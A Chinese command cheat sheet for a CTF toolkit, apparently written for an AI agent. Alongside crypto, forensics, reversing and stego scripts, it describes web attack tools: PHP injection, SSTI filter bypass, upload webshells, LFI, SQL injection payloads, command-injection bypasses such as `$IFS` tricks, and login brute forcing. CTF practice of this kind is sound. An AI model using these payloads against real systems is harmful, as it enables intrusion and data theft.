# 命令速查

脚本平铺在 `$SKILL/scripts/` 下。`$SKILL` 指本技能根目录（即本技能安装目录）。

环境提示：除隐写类脚本需要 Pillow（`lsb_audio.py` 另需 numpy）外，其余纯标准库。

---

## 密码学（crypto）

### run_crypto.py 一键编排

```
python "$SKILL/scripts/run_crypto.py" "ZmxhZ3tjcnlwdG9fc21va2V9"
python "$SKILL/scripts/run_crypto.py" ./attachment.txt
```

自动判定输入类型：先跑编码链解码，再跑古典密码。输出 `>>> flag{...}` 后立即结束。

### encoding.py 编码链自动解码

```
python "$SKILL/scripts/encoding.py" "<乱码>"
python "$SKILL/scripts/encoding.py" -f input.txt --max-depth 15
```

覆盖 base64 / base32 / base85 / base16 / hex / rot13 / rot47 / url / reverse 的任意组合，逐层剥离。多层套娃类题目优先用它。

### classical.py 古典密码

```
python "$SKILL/scripts/classical.py" "<密文>"
python "$SKILL/scripts/classical.py" "<密文>" --key "SECRET"
```

覆盖 Caesar / Atbash / Affine / Vigenere（无密钥时走频率分析）/ Rail-Fence / Bacon / Playfair。Vigenere 在短文本上频率分析可能不准，建议核对多个候选。

### rsa_attacks.py

```
python "$SKILL/scripts/rsa_attacks.py" <N> <E> <C>
python "$SKILL/scripts/rsa_attacks.py" <N> <E> <C> --phi <phi>
python "$SKILL/scripts/rsa_attacks.py" <N> <E> <C> --d <d>
```

自动尝试：小 e 开方、Wiener 连分数、费马分解、p/q 相近。已知 phi 或 d 时直接解密。

### modular.py 数论库

作为模块导入使用：

```python
import modular as M
M.gcd(a, b);      M.modinv(a, m);   M.crt(residues, moduli)
M.is_prime(n);    M.int_sqrt(n);    M.tonelli(n, p)
M.pollard_rho(n); M.wiener(e, n)
```

### mt19937.py

```
python "$SKILL/scripts/mt19937.py" predict <624 个连续输出>
```

状态恢复并预测后续输出。也支持 LCG：给两个或三个输出即可解出 a / c / m。

### hashid.py

```
python "$SKILL/scripts/hashid.py" 5d41402abc4b2a76b9719d911017c592
```

按长度、字符集、前缀给出候选列表。32 位十六进制会同时匹配 MD4 / MD5 / NTLM / LM / RIPEMD-128，需结合题目上下文判断。

---

## 取证（forensic）

### carve.py 文件雕刻

```
python "$SKILL/scripts/carve.py" disk.bin -o out/
```

扫描字节流中的已知魔数，切出 PNG / GIF / JPG / ZIP / GZIP / PDF / ELF / RAR / 7z / BMP / PE / OGG / WAV。
切出的片段未必是完整文件（可能被截断或二次加密），需进一步验证。

### pcap_analyze.py

```
python "$SKILL/scripts/pcap_analyze.py" capture.pcap
```

手写 libpcap 解析（Ethernet / IPv4 / TCP / UDP），提取每条流的载荷并搜索 flag 与可读字符串，不依赖 scapy。
HTTP 明文可直接阅读；TLS 只能看 SNI 与证书信息。

### pdf_analyze.py

```
python "$SKILL/scripts/pdf_analyze.py" doc.pdf
python "$SKILL/scripts/pdf_analyze.py" doc.pdf --no-exit
```

提取 FlateDecode 流（自动解压）、内嵌文件、JavaScript、URI、字符串。`--no-exit` 用于需要看全部结果而非首次命中就停止的场景。

---

## 逆向（re）

### elf_pe.py

```
python "$SKILL/scripts/elf_pe.py" sample.exe --strings
python "$SKILL/scripts/elf_pe.py" sample.elf --json
```

解析 ELF / PE 的文件头、节区、段、符号、导入表，并提取 strings。不依赖 readelf 或 objdump。

### rop_helper.py

```
objdump -d ./vuln > d.txt
python "$SKILL/scripts/rop_helper.py" < d.txt
```

从反汇编文本中提取 `ret`、`syscall; ret`、`pop reg; ret`、`leave; ret` 等常用 gadget。同时兼容 AT&T 的 `%rdi` 与 Intel 的 `rdi` 写法。

### angr_template.py

```
pip install angr
python "$SKILL/scripts/angr_template.py" ./crackme
```

符号执行模板，需修改三处：入口地址、目标地址、需要避开的地址。跑不出结果时优先检查 find / avoid 的设置。

---

## 隐写与 Misc（stego）

### run_stego.py 一键扫描（首选）

```
python "$SKILL/scripts/run_stego.py" xxx.png
python "$SKILL/scripts/run_stego.py" xxx.png --deep
python "$SKILL/scripts/run_stego.py" xxx.zip --zip-timeout 600
```

流程：forensic_scan → 按扩展名分流（图片走 lsb_deep、音频走 lsb_audio、zip 走 zip_real_crack）→ misc_auto。任一环节命中 flag 即停止。
`--deep` 会扫 bit 0-7、抽样步长、列优先，耗时显著增加。`--zip-timeout` 用于真加密 ZIP 的明文攻击，大包可能需要数分钟。

### forensic_scan.py

```
python "$SKILL/scripts/forensic_scan.py" file.bin -m 6
```

类型识别、字符串提取、附加数据雕刻、EXIF、PNG IEND 之后的数据、内嵌 ZIP/GZIP/RAR 自动解压并搜索 flag。

### lsb_deep.py 综合 LSB

```
python "$SKILL/scripts/lsb_deep.py" x.png --out x.lsb_all.bin
python "$SKILL/scripts/lsb_deep.py" x.png --deep
```

覆盖 RGB / RGBA（含 alpha）/ P（调色板），通道序 rgb 与 bgr，行优先与列优先，bit 0-7，lsb 与 msb，抽样步长，并自动做二次解码（base64 / hex / gzip / rot）。
`--out` 导出的原始位流可交给 `strings` 或 `misc_auto.py` 继续处理。

### lsb_image.py / lsb_audio.py

```
python "$SKILL/scripts/lsb_image.py" x.png
python "$SKILL/scripts/lsb_audio.py" x.wav --spectrogram spec.png
```

音频的 `--spectrogram` 会导出频谱图。频谱中藏文字或图形是常见题型，必须看一眼频谱图。

### palette_lsb.py

```
python "$SKILL/scripts/palette_lsb.py" x.png
```

PNG color type 3（索引色）专用。Pillow 的 `convert("RGB")` 会把调色板展开成像素，导致通用 LSB 工具漏检，这类图必须单独处理。
同时会修复 PLTE 块的 CRC——CRC 被破坏时 Pillow 会直接拒绝打开文件。

### zip_diag.py / zip_real_crack.py

```
python "$SKILL/scripts/zip_diag.py" x.zip
python "$SKILL/scripts/zip_real_crack.py" x.zip
python "$SKILL/scripts/zip_real_crack.py" x.zip --keys K0 K1 K2 --entry flag.png
python "$SKILL/scripts/zip_real_crack.py" x.zip --plaintext 0 <hex> --entry a.txt
```

判定规则：`加密 = 本地头 bit0 | 中央目录 bit0 | (method==0 且 csize == usize+12)`。
只看标志位会被同时篡改两个 bit 的题目骗过，必须用 `csize == usize+12` 这条硬指标交叉确认。

真加密走 bkcrack 已知明文攻击，需要外部程序：放入 `scripts/tools/bkcrack-1.7.0-win64/` 或设置环境变量 `BKRACK`。
PNG 文件头（`89504e470d0a1a0a0000000d49484452`）可直接作为已知明文。

### misc_auto.py

```
python "$SKILL/scripts/misc_auto.py" suspicious.txt
```

编码链、零宽字符、PNG 宽高 CRC 暴破、GIF 分帧、ZIP 伪加密，多层递归。**完全没思路的杂项先交给它。**

### _vis_enhance.py / _jpeg_seg.py / _deep_scan.py

```
python "$SKILL/scripts/_vis_enhance.py" a.png [b.png]
python "$SKILL/scripts/_jpeg_seg.py" x.jpg
python "$SKILL/scripts/_deep_scan.py" x.jpg
```

- `_vis_enhance.py`：在图片同级生成 `_vis/` 目录，输出各通道、LSB 位平面、对比度拉伸结果；给两张图时额外做差分与 XOR。
- `_jpeg_seg.py`：枚举 JPEG 各段，导出 COM / APPn 段中的可读内容。
- `_deep_scan.py`：段结构、签名、字符串、SOI-EOI、尾部数据、熵值分析。

## 排查顺序

图片类题目按此顺序尝试，不要跳步：

1. `run_stego.py`（快速档）
2. `run_stego.py --deep`
3. `_vis_enhance.py` 看视觉层
4. `misc_auto.py` 看编码层
5. `_deep_scan.py` 看结构层
6. 手工：确认图片是否为索引色（是则走 `palette_lsb.py`）、检查 IEND 后是否有追加数据


## Web 前端（web_obf_decode.py）

还原 obfuscator.io 风格的 JS 字符串混淆（base64 → atob → UTF-8 → RC4）：

```
python "$SKILL/scripts/web_obf_decode.py" --js Player.js
python "$SKILL/scripts/web_obf_decode.py" --b64 "ZUXDiiA=" --key "fhy)"
python "$SKILL/scripts/web_obf_decode.py" --b64 "<串>" --brute "fhy)" "GK)i" "dhCd"
```

- `--js`：自动提取字符串表、解码函数与调用点，按「每个索引首次调用时的密钥」逐个还原，输出 `[OK]`/`[??]` 标记。
- `--b64` + `--key`：单串解密。
- `--brute`：候选密钥逐个试，只打印可读结果。

**关键机关**：解码器按索引缓存结果，密钥在调用点第二个参数上；若先用错误密钥调过某索引，之后会一直返回乱码。所以要么用 `--js` 自动模式，要么确保每个索引首次调用就用对密钥。


## Web PHP 拼接逃逸（web_php_inject.py）

适用：源码把可控值拼进单引号字符串写入 `.php` 文件、且生成的文件名被回显。

```
python "$SKILL/scripts/web_php_inject.py" --url <URL> --probe
python "$SKILL/scripts/web_php_inject.py" --url <URL> --cmd "cat /fla*"
python "$SKILL/scripts/web_php_inject.py" --url <URL> --cmd "id" --template array_expr --raw
```

- 默认先对 3 种逃逸模板各发一次**无害 `print(标记)` 探针**，选中能成立的那个（500 = 该模板生成的文件语法错误，是有用的证伪信号），再执行 `--cmd`。
- `--param` 改可控参数名（默认 `cmd`）；`--template` 跳过探测直接指定；`--probe` 只探测不执行。
- 命令默认经 `base64_decode()` 传入，payload 里只有纯 base64，**不会与单引号字面量冲突，也能绕开关键字过滤**；`--raw` 则直接拼命令（此时命令内不得含单引号）。
- 内置模板：`array_expr`（`', <expr>];//`，对应 `return ['k'=>'<V>',]; `）、`close_stmt`（`'; <expr>;//`）、`backslash`（反斜杠转义尾部引号）。关键都是**用 `//` 吞掉源码固定追加的后缀**。
- 输出尾部会自动按 `DASCTF|CTF2|flag|FLAG` 多前缀提取 flag，不预设格式。


## Web SSTI 强过滤绕过（web_ssti_bypass.py）

适用：输入被回显、`{{7*7}}` 渲染为 `49`，且存在字符级 + 关键词级双重黑名单。

```
python "$SKILL/scripts/web_ssti_bypass.py" --url <URL> --probe
python "$SKILL/scripts/web_ssti_bypass.py" --url <URL> --read /flag
python "$SKILL/scripts/web_ssti_bypass.py" --url <URL> --cmd "cat /flag"
python "$SKILL/scripts/web_ssti_bypass.py" --url <URL> --environ
python "$SKILL/scripts/web_ssti_bypass.py" --url <URL> --listdir /
```

- `--probe`：只确认 SSTI、逐字符逐词探测黑名单、找下划线来源，不发攻击 payload。
- 其余四个动作互斥：`--read` 走 `__builtins__.open`，`--cmd` 走 `os.popen`（两条独立链路可互相印证），`--environ` 看环境变量，`--listdir` 列目录（**先确认文件名再读，别猜路径**）。
- `--path` / `--param` / `--method` / `--extra` 适配不同提交接口（默认 `POST /login`、参数 `username`、附带 `password=x`）。
- 工具自动完成：`dict(xxx=1)|first` 免引号造串、`|attr` 代点号、`|batch(N)|first|last` 从 `config|string` 钓 `_`、黑名单词拆两半 `~` 拼接、`chr(N)` 生成命令里的特殊字符；**发送前做黑名单自检**，并用前缀 `{{7*7}}==49` 自检模板语法。
- 输出按 `DASCTF|CTF2|flag|FLAG` 多前缀提取 flag。


## Web 文件上传黑名单绕过（web_upload_bypass.py）

适用：上传页有后缀黑名单（「不要PHP文件！」）、成功后回显落盘路径、后端 Apache + mod_php。

```
python "$SKILL/scripts/web_upload_bypass.py" --url <上传页URL> --probe
python "$SKILL/scripts/web_upload_bypass.py" --url <上传页URL> --read /var/www/html/flag.php
python "$SKILL/scripts/web_upload_bypass.py" --url <上传页URL> --cmd "cat /fla*"
python "$SKILL/scripts/web_upload_bypass.py" --url <上传页URL> --read /flag --suffix .pht --field file
```

- `--probe`：同一份 GIF 图片马配 20 个候选后缀各传一次，输出「拦截 / 落盘 / 判别」三列，**精确定位哪个后缀真被 PHP 执行**，不提 flag。
- `--read` 读远程文件（默认 `/var/www/html/flag.php`）、`--cmd` 执行命令；不指定 `--suffix` 时自动跑一次探测并选用第一个可执行后缀。
- `--field` 改上传字段名（默认 `file`）；工具自动从响应里抠 `/var/www/html/...` 或 `uploads/...` 落盘路径并换算成 URL。
- **关键判据**：判别执行与否用「响应含 `<?php` 原文 = 静态，否则含 MARK = 执行」，不能只查标记串是否出现（标记串也在文件原文里，会全量误报）。
- 输出按 `DASCTF|CTF2|flag|FLAG` 多前缀提取 flag。


## Web 白名单文件包含 LFI（web_lfi_whitelist.py）

适用：源码（常在 `source.php` 注释里给出）有白名单 `checkFile`，三重判定后 `include $_REQUEST['file']`，且校验用截断/解码串、包含用原始串（两者不一致）。

```
python "$SKILL/scripts/web_lfi_whitelist.py" --url http://T/source.php --target ffffllllaaaagggg
python "$SKILL/scripts/web_lfi_whitelist.py" --url http://T/source.php --check-only
python "$SKILL/scripts/web_lfi_whitelist.py" --url http://T/source.php --target /etc/passwd --param file --depth 3 6
python "$SKILL/scripts/web_lfi_whitelist.py" --url http://T/source.php --target flag.php --whitelist source.php hint.php
```

- `--check-only`：只在本地复刻 `checkFile` 三重判定，打印「能过白名单」的构造，**不发靶机请求**，用来先验证假设。
- 默认流程：先本地筛构造（明文 `?` 走 ②、`%3f` 走 ③、`%253f` 二次编码常被判拒绝），再逐个发请求，**命中 flag 格式即停**，不做全量爆破。
- `--target` 目标文件名（默认 `ffffllllaaaagggg`，hint 常直给）、`--param` 可控参数名（默认 `file`）、`--whitelist` 白名单值、`--depth` 穿越层数候选。
- 读到的内容无 flag 但 size 明显变大时会打印 `[READ]` 提示（可能读到了 `/etc/passwd` 等非 flag 文件）。


## Web 经典注入三件套（web_classic_inject.py）

统一原语：**可控输入被拼进解释器字符串**。三模式各对应一种解释器，命中 flag 即停。

```
python "$SKILL/scripts/web_classic_inject.py" --url http://T/check.php --mode sqli --param username --extra password=x
python "$SKILL/scripts/web_classic_inject.py" --url http://T/ --mode filter --param file --resource flag.php
python "$SKILL/scripts/web_classic_inject.py" --url http://T/ --mode cmd --param target --cmd "cat /flag"
python "$SKILL/scripts/web_classic_inject.py" --url http://T/ --mode cmd --param target --probe
```

- `--mode sqli`：先基线 + 单引号探针确认 SQL 报错（报错即语句形状图），再逐个试闭合形态，命中即停。
- `--mode filter`：`php://filter/read=convert.base64-encode/resource=<文件>` 读被包含文件源码，抓 base64 解回，flag 常在注释/变量里（include 只 echo 提示时不显示）。
- `--mode cmd`：`--probe` 只做无害 `echo` 探分隔符；默认先 `--locate` 列目录定位文件名再 `--cmd` 读，按行滤掉 ping 噪音。
- `--method GET|POST`、`--param` 可控参数名、`--extra k=v` 附加参数、`--prefix` ping 前缀。
- 所有模式输出按 `CTF2|DASCTF|flag|FLAG` 多前缀提取，不做字典爆破。


## Web union 数据通道（web_sqli_union.py）

适用：字符型注入已确认，但万能密码只回显第一行（flag 在别的表/行）。顺序固定：单引号探针 → 定列数 → 定回显位 → 爆库表列 → 逐表 dump。

```
python "$SKILL/scripts/web_sqli_union.py" --url http://T/check.php --param username --extra password=x
python "$SKILL/scripts/web_sqli_union.py" --url http://T/check.php --probe-only
python "$SKILL/scripts/web_sqli_union.py" --url http://T/check.php --tables geekuser,l0ve1ysq1
python "$SKILL/scripts/web_sqli_union.py" --url http://T/check.php --dump-table l0ve1ysq1
python "$SKILL/scripts/web_sqli_union.py" --url http://T/check.php --expr "version()"
```

- **核心防坑**：定回显位用 hex 字面量 `0x4354464d41524b3737`（即 `CTFMARK77`），并要求响应不含 SQL 报错。裸标记会被 MySQL 当列名，`Unknown column` 报错信息回显标记 → 误判回显位。
- `--extra k=v` 附加参数、`--method GET|POST`、`--max-cols` 列数上限、`--probe-only` 只定形状、`--tables` 手动给表名、`--dump-table` 只取一张表、`--expr` 只跑一个表达式。
- 自动解析 `group_concat` 的「逗号分隔无空格」段；表/列名都从 `information_schema` 实测，不套题名。命中 flag 即停。


## Web 堆叠注入与表达式拼接（web_sqli_stack.py）

适用两种形态：A) `1';show databases;#` 有效但 `select`/`.` 被黑名单拦 → `SHOW` + `HANDLER` 读取；B) 输入被拼成 `select <query>||flag from Flag` → `--expr '*,1'` 或改 `sql_mode`。

```
python "$SKILL/scripts/web_sqli_stack.py" --url http://T/ --param inject --probe
python "$SKILL/scripts/web_sqli_stack.py" --url http://T/ --param inject
python "$SKILL/scripts/web_sqli_stack.py" --url http://T/ --param inject --handler-table 1919810931114514
python "$SKILL/scripts/web_sqli_stack.py" --url http://T/ --param query --method POST --expr '*,1'
python "$SKILL/scripts/web_sqli_stack.py" --url http://T/ --param query --method POST --expr '1;set sql_mode=PIPES_AS_CONCAT;select 1'
```

- `--probe`：只画规则（基线 / 单引号 / 堆叠是否可用 / `select` 是否被拦），打印响应样本，不发后续请求。
- auto 模式：`show tables` → `show columns from \`tbl\`` → `handler \`tbl\` open; handler \`tbl\` read first;#`，全程不写 `select`、不含点号，只读无副作用。
- `--expr` 直接提交表达式，覆盖「返回值 ≠ 输入」的模板推断题；`*,1` 展开原表列，`PIPES_AS_CONCAT` 把 `||` 从逻辑或改成字符串拼接（需堆叠/multi_query 生效）。


## Web 命令注入过滤绕过（web_cmd_bypass.py）

适用：ping 型命令注入，且过滤会回明确文案（`fxck your space!` / `fxck your flag!`）。先用无空格探针把规则画出来，再等价改写。

```
python "$SKILL/scripts/web_cmd_bypass.py" --url http://T/ --param ip --probe
python "$SKILL/scripts/web_cmd_bypass.py" --url http://T/ --param ip
python "$SKILL/scripts/web_cmd_bypass.py" --url http://T/ --param ip --cmd 'cat$IFS$9`ls`'
```

- `--probe` 打印四类探针（空格 / `$IFS` / flag 字样 / 列目录）的原始响应，并给出「空格被禁、`$IFS` 可用、顺序正则被禁」三项判定。
- auto 模式按推理顺序试等价改写：`;a=g;cat$IFS$9fla$a.php`（把 `g` 提前破坏 `/.*f.*l.*a.*g.*/`）、`;b=ag;...`、反引号 `` `ls` `` 让 shell 现场生成文件名。
- `--prefix` ping 前缀（默认 `127.0.0.1`）、`--method`、`--extra`、`--cmd` 自定义命令体。**探针自身必须满足已知过滤**，否则会误判「分隔符被禁」。


## pcap TCP 乱序重组（pcap_restream.py）

适用：pcap/pcapng 里抓到的文件片段**顺序错乱**，按首尾签名切出来是残图/残包。依赖 `scapy`。

```
python3 "$SKILL/scripts/pcap_restream.py" cap.pcapng --list
python3 "$SKILL/scripts/pcap_restream.py" cap.pcapng --search 'form-data'
python3 "$SKILL/scripts/pcap_restream.py" cap.pcapng --flow 4 --out flow4.bin
```

- `--list`：按四元组列出每条流的方向与字节数（同一连接两个方向是两条）。
- `--search <str>`：只打印含该关键字的流，并给出命中位置前后 320 字节上下文——用来快速定位 `Content-Disposition` / `GET /` / 凭据。
- `--flow N --out f`：导出第 N 条流（已按 seq 排序、重叠截断、空洞补零）。导出的 HTTP 流可直接在流内取 `FFD8..FFD9`、`PK..`、`Rar!..` 等容器。
- 局限：只做 TCP 载荷重组，不重组分片 IP、不做 TLS 解密（见下一节）。

## TLS-RSA 流量解密（tls_rsa_decrypt.py）

适用：pcap 中泄露了服务器 RSA 私钥（FTP/HTTP 明文传输或附件给出），且握手用 `TLS_RSA_WITH_*`（0x000a 3DES / 0x002f AES128 / 0x0035 AES256）。依赖 `scapy` + `cryptography`。

```
python3 "$SKILL/scripts/tls_rsa_decrypt.py" cap.pcap --key ssc.key --ip 52.214.142.175 --port 443
python3 "$SKILL/scripts/tls_rsa_decrypt.py" cap.pcap --key ssc.key --dump    # 打印全部明文
```

- 自动做：按连接**双向**合并、展开一条记录里的多个 handshake、`ClientKeyExchange` 用私钥 PKCS1v15 解 premaster、TLS1.0/1.1 的 MD5⊕SHA1 PRF 派生 key_block、按方向选 C/S key 与 IV、3DES/AES-CBC 逐记录解密去 padding。
- 会话复用：无 `CKE` 的连接会用 ServerHello 的 `session_id` 去匹配已解出的完整握手，复用同 master 并按本连接 random 重算 key_block。
- 不支持：ECDHE/ECDSA 套件（`0xc02f` 等，需 SSLKEYLOG）；TLS1.3。
- 判据：先看 ServerHello 的 cipher。`0x000a/0x002f/0x0035` 可解；`0xc0xx` 一律放弃，转「私钥当客户端证书」思路。


## 新沙箱引导（sandbox_bootstrap.sh）

**定时任务、新会话、以及任何「独立沙箱」的第一步。** 60 秒补齐 CTF 常用工具，幂等。

```
bash "$SKILL/scripts/sandbox_bootstrap.sh"          # 常规模块
bash "$SKILL/scripts/sandbox_bootstrap.sh" --full   # 追加 angr / pwntools
```

- 装：`unrar`(rarlab 官方静态包，能解 RAR5) / `7z` / `unzip` / `binwalk` / `upx` / `pycryptodome` / `gmpy2` / `z3` / `opencv` / `zxing-cpp` / `capstone` / `scapy` / `crypto-js`(node)。
- 打印 `OK:` 与 `MISS:` 两行清单，`READY` 结尾。MISS 项不影响主流程。
- 为什么需要：一次 20 题里 7 题「跳过」的真实原因是环境缺 RAR / Rabbit / 电码表，**不是不会做**。

## RSA 非标准参数（rsa_extra.py）

```
python3 "$SKILL/scripts/rsa_extra.py" --n N --e 65537 --c C --dp DP      # dp 泄露
python3 "$SKILL/scripts/rsa_extra.py" --n N --e 3 --c C --small-e        # 小 e 开方
python3 "$SKILL/scripts/rsa_extra.py" --p P --q Q --e 65537 --c C        # 已知 p q
python3 "$SKILL/scripts/rsa_extra.py" --pq-sum S --phi F --e E --c C     # p+q 与 (p±1)(q±1)
python3 "$SKILL/scripts/rsa_extra.py" --n N --factordb                   # 查表兜底
```

- `--pq-sum` 自动判两种变体：`f=(p+1)(q+1)` → `n=f-s-1`；`f=(p-1)(q-1)` → `n=f+s-1`，用「判别式是否完全平方 + p*q==n」校验。
- 分解兜底顺序：小因子试除 → `--rho` → `--fermat` → `--factordb`（617 位这类先查 factordb）。
- 解出后自动尝试大端/小端字节还原并搜 `flag{}`。

## 古典密码一条链（crypto_chain.py）

```
python3 "$SKILL/scripts/crypto_chain.py" morse "-.... -.... ..." --hex-chain
python3 "$SKILL/scripts/crypto_chain.py" xor --cipher 0a1b --key 0f0e
python3 "$SKILL/scripts/crypto_chain.py" xor --cipher 0a1b --xor-with 0f0e   # 等长异或
python3 "$SKILL/scripts/crypto_chain.py" md5mask --hash '671c???1de?...' --template 'flag{???}'
python3 "$SKILL/scripts/crypto_chain.py" rabbit 'U2FsdGVkX1/...' --password Rabbit
python3 "$SKILL/scripts/crypto_chain.py" ic  <纯字母串>        # 判单表/多表
python3 "$SKILL/scripts/crypto_chain.py" subst <纯字母串>      # 退火求解单表替换
```

- `morse --hex-chain`：解出只含 `0-9a-f` 时自动当 hex 再转 ASCII（Morse→hex→明文的高频链）。
- `md5mask`：hash 侧 `?` 是通配符，**爆破的是明文**，`--template` 指定明文里哪些位未知。
- `rabbit`：走 node + crypto-js，支持 `Salted__` 的 OpenSSL 格式与常见口令字典。
- `subst`：模拟退火 + bigram/trigram + 常用词评分。**已知边界：>150 字符可用，<80 字符不可靠，短文本请人工按词形推。**

## 口令爆破（web_login_brute.py）

```
python3 "$SKILL/scripts/web_login_brute.py" --url 'http://t/index.php' --digits 4 \
    --params 'username=admin&password={PWD}' --contains 'flag{'
```

- `{PWD}` 是口令占位；`--digits 4` 表示 4 位数字；也可 `--wordlist`。
- 命中判定优先级：`--contains` > `--regex` > 响应长度与基线差 `> --diff`。
- 未命中会打印响应长度分布 top5，用来判断是该换特征串还是该换参数名。
- 实测 10⁴ 次 1.2 秒（长连接）；用 shell 循环 fork curl 要 3 分钟。

## 做题记录沉淀（harvest.py）

把「做过的题」写成 cases + playbook 条目，自动 bump 版本号。

```
python3 "$SKILL/scripts/harvest.py" --from notes.jsonl --dry-run
python3 "$SKILL/scripts/harvest.py" --from notes.jsonl
```

- 输入 JSONL：`{"fid","cat","diff","name","signal","key","trap"}` 七字段。
- 去重靠 `.harvest_index.json`（记录已沉淀的 fid），重复导入自动跳过。
- **定位**：它只搬「信号/突破口/陷阱」这三行，推理链仍要人工补 —— 这是故意的，机械能做的部分自动化，思考部分不自动化。

## 无人值守回写（auto_harvest.sh）

定时任务只有一个活要干对：**跑完的时候技能库真的变了**。`harvest.py` 负责写，`auto_harvest.sh` 负责「什么时候写、写坏了怎么办」。

```
bash "$SKILL/scripts/auto_harvest.sh"          # 扫 ../_harvest/*.jsonl 并导入
bash "$SKILL/scripts/auto_harvest.sh" --check  # 只自检，不写
bash "$SKILL/scripts/auto_harvest.sh" 某文件.jsonl
```

- 输入约定：技能库同级的 `_harvest/YYYYMMDD.jsonl`，每行一题，字段同 `harvest.py`。
- 导入前把 `playbook.md` / `SKILL.md` 备份到临时目录；`harvest.py` 非 0 退出就回滚，并删掉本批以 `-auto-` 命名的新 case。
- 导入成功且确实新增了 case，就把输入移到 `_harvest/.done/`（带时分秒后缀），避免下次重复扫。
- 自检口径：`cases ≥ 59`、`playbook 条目 ≥ 64`、`SKILL.md` 里的计数与实际条目数一致；不一致就地 `sed` 修正并打印 `WARN`。
- 退出码：`0` 正常 / `1` 导入失败已回滚 / `2` 自检不通过。任务侧只认 `HARVEST rc=0`。
- 与 `harvest.py` 的分工：后者是纯函数式的「数据 → 文件」，前者管事务（备份、回滚、归档、校验）。要改写入格式改 `harvest.py`，要改流程改这里。

配套的任务侧动作（写在任务提示词里，不依赖模型自觉）：

```
run.py done <fid> --note "信号|突破口|陷阱"    # 每题一行 → ~/ctf/harvest.jsonl
run.py wrap                                    # 投递到 _harvest/ 并当场调用本脚本
```

`wrap` 在检测不到技能库目录时不会静默失败，而是打印 `NO_WORKSPACE` 并逐行吐出 `fid|cat|diff|name|signal|key|trap`，把这段粘回主会话再 `--text` 导入即可。
